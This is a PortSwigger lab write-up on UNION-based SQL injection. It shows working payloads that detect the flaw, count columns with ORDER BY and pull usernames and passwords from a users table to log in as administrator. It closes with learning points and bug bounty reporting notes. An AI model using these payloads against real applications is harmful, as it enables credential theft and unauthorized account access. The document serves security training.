## Lab Goal

Perform a **SQL Injection UNION attack** to retrieve usernames and passwords from another database table, then use the extracted credentials to log in as the **administrator** user.

---

# Vulnerability

The application displays products based on a category parameter.

Example request:

```http
GET /filter?category=Accessories
```

The backend query is likely similar to:

```sql
SELECT name, description
FROM products
WHERE category='Accessories';
```

The application allows user input to directly modify the SQL query.

---

# Discovery

Testing a single quote:

```sql
'
```

Request:

```http
/filter?category=Accessories'
```

Response:

```
Internal Server Error
```

This indicates that the `category` parameter is vulnerable to SQL Injection.

The error suggests that the input is breaking the SQL query syntax.

---

# Finding Number of Columns

For a UNION attack, we need to know how many columns the original query returns.

Technique:

```sql
ORDER BY
```

---

## Test Column Count

First attempt:

```sql
' ORDER BY 3--
```

Result:

```
Internal Server Error
```

Meaning:

The query does not contain 3 columns.

---

Second attempt:

```sql
' ORDER BY 2--
```

Result:

```
Success
```

Meaning:

The original query contains **2 columns**.

---

# UNION Column Matching

Now we need to create a UNION query with the same number of columns.

Test:

```sql
' UNION SELECT NULL,NULL--
```

Response:

```
Success
```

This confirms:

- UNION works.
- Number of columns is correct.
- The injection point is exploitable.

---

# Database Information

The lab provided information:

Table:

```
users
```

Columns:

```
username

password
```

Goal:

Retrieve:

```
username + password
```

---

# Exploitation

Payload:

```sql
' UNION SELECT username,password FROM users--
```

Final request:

```http
GET /filter?category=Accessories' UNION SELECT username,password FROM users--
```

---

# Final SQL Query

Original:

```sql
SELECT name,description
FROM products
WHERE category='Accessories';
```

After injection:

```sql
SELECT name,description
FROM products
WHERE category='Accessories'

UNION

SELECT username,password
FROM users--
```

---

# Why It Works

The UNION operator combines results from two SELECT statements.

Original query:

```
Products table
```

Injected query:

```
Users table
```

The database returns both results together.

The application displays the usernames and passwords from the `users` table.

---

# Extracted Data

Example:

```
administrator : password_hash

carlos : password_hash
```

The administrator credentials can then be used to log in.

---

# UNION Attack Workflow

```
Find Injection Point

        ↓

Trigger SQL Error

        ↓

Find Number of Columns

        ↓

Confirm UNION Works

        ↓

Find Reflected Columns

        ↓

Identify Interesting Tables

        ↓

Extract Sensitive Data

        ↓

Verify Impact
```

---

# Key Learning Points

- UNION attacks allow combining results from different SQL queries.
- The number of columns in the UNION query must match the original query.
- `ORDER BY` is a common technique to identify column count.
- `NULL` values are used to test UNION compatibility.
- Once the database structure is known, sensitive data can be extracted.

---

# Important SQL Injection Techniques Used

## 1. Error Detection

Payload:

```sql
'
```

Purpose:

Break the SQL syntax and confirm injection.

---

## 2. Column Enumeration

Payload:

```sql
' ORDER BY 3--
```

Purpose:

Find maximum number of columns.

---

## 3. UNION Confirmation

Payload:

```sql
' UNION SELECT NULL,NULL--
```

Purpose:

Confirm UNION injection.

---

## 4. Data Extraction

Payload:

```sql
' UNION SELECT username,password FROM users--
```

Purpose:

Retrieve sensitive data.

---

# Bug Bounty Notes

When finding UNION SQL Injection in real applications:

Prioritize extracting:

```
users

accounts

admins

tokens

api_keys

configuration
```

Avoid dumping the entire database.

A small amount of sensitive data is usually enough to prove impact.

---

# Reporting Impact

Example:

```
The category parameter is vulnerable to SQL Injection.
An attacker can execute arbitrary SQL queries and retrieve sensitive information from the database, including user credentials.
```

---

# PortSwigger Lab

**Category:**
SQL Injection → UNION Attacks

**Technique:**
UNION-based SQL Injection

**Lab:**

SQL injection UNION attack, retrieving data from other tables